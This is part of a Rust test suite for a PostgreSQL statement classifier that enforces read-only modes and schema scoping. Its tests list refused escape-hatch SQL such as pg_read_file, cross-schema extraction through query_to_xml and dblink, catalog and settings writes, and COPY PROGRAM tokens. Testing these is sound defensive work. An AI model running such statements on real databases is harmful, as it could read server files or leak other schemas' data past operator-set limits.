            let classification = classify_ok(sql);
            assert!(
                classification.destructive_reason.is_some(),
                "{sql} was not flagged even though the classifier cannot see inside its body"
            );
        }
    }

    #[test]
    fn statements_that_cannot_run_inside_a_transaction_are_marked() {
        assert!(classify_ok("CREATE INDEX CONCURRENTLY i ON orders (a)").runs_outside_transaction);
        assert!(classify_ok("REINDEX TABLE CONCURRENTLY orders").runs_outside_transaction);
        assert!(classify_ok("VACUUM orders").runs_outside_transaction);
        assert!(classify_ok("CREATE DATABASE d").runs_outside_transaction);
        assert!(!classify_ok("CREATE INDEX i ON orders (a)").runs_outside_transaction);
        assert!(!classify_ok("SELECT 1").runs_outside_transaction);
    }

    #[test]
    fn an_explain_without_analyze_never_executes_but_still_scans_for_escape_hatches() {
        let plain = classify_ok("EXPLAIN DELETE FROM orders");
        assert_eq!(plain.class, StatementClass::Read);
        assert!(!plain.explain_analyze);
        assert!(plain.destructive_reason.is_none());
        let analyzed = classify_ok("EXPLAIN (ANALYZE) DELETE FROM orders");
        assert_eq!(analyzed.class, StatementClass::Write);
        assert!(analyzed.explain_analyze);
        let off = classify_ok("EXPLAIN (ANALYZE OFF) DELETE FROM orders");
        assert_eq!(off.class, StatementClass::Read);
        refused("EXPLAIN SELECT pg_read_file('x')", Mode::ReadWrite);
    }

    #[test]
    fn a_pooled_scope_requires_qualified_names() {
        let scope = SchemaScope {
            schema: "app",
            require_qualified_names: true,
        };
        let bare = classify_ok("SELECT * FROM orders");
        let error = authorize(&bare, Mode::ReadOnly, &scope).unwrap_err();
        assert!(error.to_string().contains("schema-qualified"), "{error}");
        let qualified = classify_ok("SELECT * FROM app.orders");
        authorize(&qualified, Mode::ReadOnly, &scope).unwrap();
        let catalog = classify_ok("SELECT * FROM pg_catalog.pg_class");
        authorize(&catalog, Mode::ReadOnly, &scope).unwrap();
        let temporary = classify_ok("SELECT * FROM pg_temp.orders");
        let error = authorize(&temporary, Mode::ReadOnly, &scope).unwrap_err();
        assert!(error.to_string().contains("pooled mode"), "{error}");
    }

    #[test]
    fn ddl_on_another_schema_is_refused_through_every_name_position() {
        for sql in [
            "CREATE TABLE other.t (a int)",
            "DROP TABLE other.t",
            "ALTER TABLE other.t ADD COLUMN b int",
            "CREATE INDEX i ON other.t (a)",
            "DROP FUNCTION other.f()",
            "CREATE FUNCTION other.f() RETURNS int LANGUAGE sql AS 'SELECT 1'",
            "INSERT INTO other.t VALUES (1)",
            "COPY other.t FROM STDIN",
            "TRUNCATE other.t",
        ] {
            let message = refused(sql, Mode::ReadWrite);
            assert!(
                message.contains("outside scoped schema"),
                "{sql}: {message}"
            );
        }
    }

    #[test]
    fn a_grant_a_comment_or_a_type_in_another_schema_is_refused() {
        for sql in [
            "GRANT SELECT ON ALL TABLES IN SCHEMA other TO r",
            "GRANT USAGE ON SCHEMA other TO r",
            "GRANT EXECUTE ON FUNCTION other.f() TO r",
            "COMMENT ON TABLE other.t IS 'x'",
            "COMMENT ON COLUMN other.t.a IS 'x'",
            "COMMENT ON SCHEMA other IS 'x'",
            "CREATE TYPE other.mood AS ENUM ('a')",
            "CREATE EXTENSION hstore SCHEMA other",
            "CREATE TRIGGER t BEFORE INSERT ON app.orders FOR EACH ROW EXECUTE FUNCTION other.f()",
        ] {
            let message = refused(sql, Mode::ReadWrite);
            assert!(message.contains("scoped schema"), "{sql}: {message}");
        }
        for sql in [
            "GRANT SELECT ON ALL TABLES IN SCHEMA app TO r",
            "GRANT USAGE ON SCHEMA app TO r",
            "GRANT EXECUTE ON FUNCTION app.f(int) TO r",
            "GRANT r TO s",
            "COMMENT ON TABLE app.t IS 'x'",
            "COMMENT ON COLUMN app.t.a IS 'x'",
            "COMMENT ON COLUMN t.a IS 'x'",
            "COMMENT ON CONSTRAINT c ON app.t IS 'x'",
            "COMMENT ON TRIGGER g ON app.t IS 'x'",
            "COMMENT ON FUNCTION app.f(int) IS 'x'",
            "COMMENT ON TYPE app.mood IS 'x'",
            "COMMENT ON SCHEMA app IS 'x'",
            "CREATE TYPE app.mood AS ENUM ('a')",
            "CREATE TYPE mood AS ENUM ('a')",
            "CREATE EXTENSION hstore SCHEMA app",
        ] {
            allowed(sql, Mode::ReadWrite);
        }
    }

    #[test]
    fn dropping_a_trigger_a_policy_or_a_rule_is_checked_by_its_table() {
        for kind in ["TRIGGER", "POLICY", "RULE"] {
            let dropped = allowed(&format!("DROP {kind} n ON app.orders"), Mode::ReadWrite);
            assert_eq!(dropped.relations.len(), 1, "{kind}");
            assert_eq!(dropped.relations[0].name, "orders", "{kind}");
            let message = refused(&format!("DROP {kind} n ON other.orders"), Mode::ReadWrite);
            assert!(message.contains("outside scoped schema"), "{message}");
        }
    }

    #[test]
    fn a_write_to_a_system_catalog_or_a_settings_view_is_refused() {
        for sql in [
            "UPDATE pg_settings SET setting = 'other' WHERE name = 'search_path'",
            "UPDATE pg_catalog.pg_settings SET setting = '0' WHERE name = 'statement_timeout'",
            "DELETE FROM pg_catalog.pg_class WHERE oid = 1",
            "WITH u AS (UPDATE pg_settings SET setting = 'x' WHERE name = 'y' RETURNING 1) SELECT * FROM u",
            "COPY pg_catalog.pg_class FROM STDIN",
        ] {
            let message = refused(sql, Mode::ReadWrite);
            assert!(message.contains("system catalog"), "{sql}: {message}");
        }
        allowed(
            "INSERT INTO app.t SELECT relname FROM pg_catalog.pg_class",
            Mode::ReadWrite,
        );
        allowed(
            "UPDATE app.pg_notes SET a = 1 WHERE id = 1",
            Mode::ReadWrite,
        );
    }

    #[test]
    fn a_password_never_reaches_the_normalized_statement() {
        for sql in [
            "CREATE ROLE r LOGIN PASSWORD 'hunter2'",
            "ALTER ROLE r WITH PASSWORD 'hunter2'",
            "INSERT INTO app.t VALUES ('hunter2')",
        ] {
            let normalized = classify_ok(sql).normalized;
            assert!(!normalized.contains("hunter2"), "{normalized}");
        }
    }

    #[test]
    fn a_function_that_runs_text_or_streams_changes_is_refused_in_every_mode() {
        for sql in [
            "SELECT query_to_xml('SELECT * FROM other.customers', true, false, '')",
            "SELECT pg_catalog.table_to_xml('other.customers', true, false, '')",
            "SELECT * FROM crosstab('SELECT a, b, c FROM other.t') AS t(a text, b text)",
            "SELECT dblink_get_result('c')",
            "SELECT * FROM pg_logical_slot_peek_changes('s', NULL, NULL)",
        ] {
            refused(sql, Mode::ReadOnly);
            refused(sql, Mode::ReadWrite);
        }
        for sql in ["SELECT pg_promote()", "SELECT nextval('app.s')"] {
            refused(sql, Mode::ReadOnly);
            assert_eq!(allowed(sql, Mode::ReadWrite).class, StatementClass::Write);
        }
    }

    #[test]
    fn a_function_call_in_another_schema_is_refused_even_in_a_read() {
        for sql in [
            "SELECT other.leak()",
            "SELECT * FROM other.leak()",
            "SELECT other.leak() FROM orders",
        ] {
            let message = refused(sql, Mode::ReadOnly);
            assert!(
                message.contains("function outside scoped schema"),
                "{sql}: {message}"
            );
        }
        let message = refused("CALL other.leak()", Mode::ReadWrite);
        assert!(
            message.contains("function outside scoped schema"),
            "{message}"
        );
        allowed("SELECT pg_catalog.now()", Mode::ReadOnly);
        allowed("SELECT app.compute()", Mode::ReadOnly);
        allowed("SELECT count(*), lower(name) FROM orders", Mode::ReadOnly);
    }

    #[test]
    fn a_schema_qualified_cast_or_operator_in_another_schema_is_refused() {
        let message = refused("SELECT 'x'::other.sometype", Mode::ReadOnly);
        assert!(
            message.contains("function outside scoped schema"),
            "{message}"
        );
        let message = refused("SELECT 1 OPERATOR(other.+) 2", Mode::ReadOnly);
        assert!(
            message.contains("function outside scoped schema"),
            "{message}"
        );
        allowed("SELECT 'x'::int4", Mode::ReadOnly);
        allowed("SELECT 'x'::app.sometype", Mode::ReadOnly);
        allowed("SELECT 1 + 2", Mode::ReadOnly);
        allowed("SELECT id::text FROM orders WHERE id = 1", Mode::ReadOnly);
    }

    #[test]
    fn a_multi_statement_input_is_refused_before_classification() {
        let error = classify("SELECT 1; SELECT 2").unwrap_err();
        assert_eq!(error.id(), ErrorId::StatementMultiple);
        assert!(error.to_string().contains('2'));
    }

    #[test]
    fn the_refusal_names_the_mode_and_the_rule() {
        let error = classify("DELETE FROM orders WHERE id = 1")
            .and_then(|classification| authorize(&classification, Mode::ReadOnly, &SCOPE))
            .unwrap_err();
        assert_eq!(error.id(), ErrorId::StatementRefused);
        let text = error.to_string();
        assert!(text.contains("read-only"), "{text}");
        assert!(text.contains("write statement"), "{text}");
        assert!(error.remedy().contains("mode"));
    }
}

#[cfg(test)]
mod properties {
    use proptest::prelude::*;

    use super::*;

    fn sql_like() -> impl Strategy<Value = String> {
        let word = prop::sample::select(vec![
            "SELECT",
            "INSERT",
            "UPDATE",
            "DELETE",
            "FROM",
            "WHERE",
            "INTO",
            "VALUES",
            "SET",
            "DROP",
            "TABLE",
            "CREATE",
            "WITH",
            "AS",
            "JOIN",
            "ON",
            "AND",
            "OR",
            "NOT",
            "NULL",
            "app.orders",
            "orders",
            "id",
            "1",
            "'text'",
            "(",
            ")",
            ",",
            "*",
            ";",
            "--",
            "/*",
            "*/",
            "$1",
            "::int",
            "pg_catalog.pg_class",
            "COPY",
            "TO",
            "PROGRAM",
            "STDIN",
        ]);
        prop::collection::vec(word, 0..24).prop_map(|words| words.join(" "))
    }

    proptest! {
        #![proptest_config(ProptestConfig::with_cases(512))]

        #[test]
        fn any_text_classifies_or_is_refused_without_a_panic(sql in "\\PC{0,200}") {
            let _ = classify(&sql);
        }

        #[test]
        fn sql_shaped_text_never_reports_a_read_that_writes(sql in sql_like()) {
            if let Ok(classification) = classify(&sql) {
                let kind = classification.kind.as_str();
                if classification.class == StatementClass::Read {
                    prop_assert!(
                        !matches!(kind, "InsertStmt" | "UpdateStmt" | "DeleteStmt" | "DropStmt" | "TruncateStmt"),
                        "{kind} classified as a read: {sql}"
                    );
                }
                prop_assert_eq!(classification.sql_sha256.len(), 64);
            }
        }
    }
}
